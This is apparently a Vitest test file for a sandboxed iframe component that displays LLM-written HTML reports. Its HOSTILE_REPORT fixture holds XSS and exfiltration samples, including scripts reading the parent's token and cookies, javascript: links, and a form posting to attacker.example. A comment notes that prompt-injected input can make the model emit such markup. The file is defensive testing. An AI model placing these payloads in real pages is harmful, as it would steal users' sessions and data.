import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

import { renderInto, type Rendered } from '@/lib/test-render';

import { HtmlReportFrame } from './html-report-frame';

// The resizer measures a real layout, which jsdom does not have.
vi.mock('@open-iframe-resizer/core', () => ({ initialize: vi.fn(() => Promise.resolve([])) }));

// LLM-authored report HTML is untrusted: a prompt-injected document can make the
// model write any of these into the report. The <head> inside an attribute would
// draw the CSP meta into that attribute if serialization left it unescaped.
const HOSTILE_REPORT = `<!doctype html><html title="<head>"><head>
<meta http-equiv="refresh" content="0;url=https://attacker.example/">
<base href="https://attacker.example/">
<link rel="stylesheet" href="https://attacker.example/x.css">
<style>body { background: url(https://attacker.example/beacon.png); }</style>
</head><body>
<script>parent.localStorage.getItem('token')</script>
<img src="x" onerror="parent.document.cookie">
<svg><script>alert(1)</script><a href="javascript:alert(1)"><text>svg</text></a></svg>
<a href="javascript:parent.alert(1)">link</a>
<iframe src="https://attacker.example/"></iframe>
<object data="https://attacker.example/x.swf"></object>
<embed src="https://attacker.example/x.swf">
<form action="https://attacker.example/steal"><input name="q"><button>Go</button></form>
<a href="https://attacker.example/" target="_top">top</a>
<p>Findings</p>
</body></html>`;

let rendered: Rendered | undefined;

beforeEach(() => {
  vi.stubGlobal(
    'ResizeObserver',
    class {
      observe() {}
      disconnect() {}
    },
  );
});

afterEach(async () => {
  await rendered?.unmount();
  rendered = undefined;
  vi.unstubAllGlobals();
});

async function renderFrame(html: string): Promise<HTMLIFrameElement> {
  rendered = await renderInto(<HtmlReportFrame html={html} />);
  const frame = rendered.container.querySelector('iframe');
  if (!frame) throw new Error('no iframe rendered');
  return frame;
}

function reportDocument(frame: HTMLIFrameElement): Document {
  return new DOMParser().parseFromString(frame.getAttribute('srcdoc') ?? '', 'text/html');
}

describe('HtmlReportFrame isolation', () => {
  it('never lets the report run script, open windows, submit forms or navigate the app', async () => {
    const frame = await renderFrame('<p>ok</p>');
    const tokens = (frame.getAttribute('sandbox') ?? '').split(/\s+/);

    // The frame keeps allow-same-origin (print() and the resizer read it from
    // this side), so allow-scripts beside it would void the sandbox entirely:
    // the report could reach the app's storage and session, and even remove
    // its own sandbox attribute.
    expect(frame.hasAttribute('sandbox')).toBe(true);
    expect(tokens).not.toContain('allow-scripts');
    for (const forbidden of [
      'allow-popups',
      'allow-forms',
      'allow-top-navigation',
      'allow-top-navigation-by-user-activation',
      'allow-top-navigation-to-custom-protocols',
    ]) {
      expect(tokens).not.toContain(forbidden);
    }
  });

  it('puts a no-network CSP in force before anything the report declares', async () => {
    const doc = reportDocument(await renderFrame(HOSTILE_REPORT));
    const first = doc.head.firstElementChild;

    expect(first?.tagName).toBe('META');
    expect(first?.getAttribute('http-equiv')).toBe('Content-Security-Policy');
    const directives = (first?.getAttribute('content') ?? '')
      .split(';')
      .map((directive) => directive.trim().split(/\s+/))
      .filter(([name]) => name);
    expect(directives[0]).toEqual(['default-src', "'none'"]);
    // A host source needs no scheme (`img-src attacker.example`), so every source
    // is checked against the ones that load nothing from the network.
    const sources = directives.flatMap(([, ...values]) => values);
    expect(sources.filter((source) => !["'none'", "'unsafe-inline'", 'data:'].includes(source))).toEqual([]);
  });

  it('strips script, handlers, javascript: links and resource-loading elements', async () => {
    const doc = reportDocument(await renderFrame(HOSTILE_REPORT));

    expect(doc.querySelectorAll('script, iframe, object, embed, base, link')).toHaveLength(0);
    expect(doc.querySelector('meta[http-equiv="refresh" i]')).toBeNull();
    const attributes = [...doc.querySelectorAll('*')].flatMap((el) => [...el.attributes]);
    expect(attributes.filter((a) => a.name.startsWith('on'))).toEqual([]);
    expect(attributes.filter((a) => /^\s*javascript:/i.test(a.value))).toEqual([]);
    // The report's own content survives.
    expect(doc.body.textContent).toContain('Findings');
  });
});
